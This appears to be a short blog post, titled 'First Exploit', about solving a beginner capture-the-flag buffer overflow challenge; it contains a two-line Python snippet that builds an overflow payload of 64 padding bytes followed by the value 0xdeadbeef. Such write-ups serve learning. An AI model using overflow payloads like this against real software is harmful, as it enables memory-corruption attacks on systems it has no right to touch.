---
title: "First Exploit"
date: 2026-05-10
draft: false
---

### Challenge: Simple Buffer Overflow
Here is how I solved the first challenge...

```python
payload = b"A" * 64 + b"\xef\xbe\xad\xde"
print(payload)
```
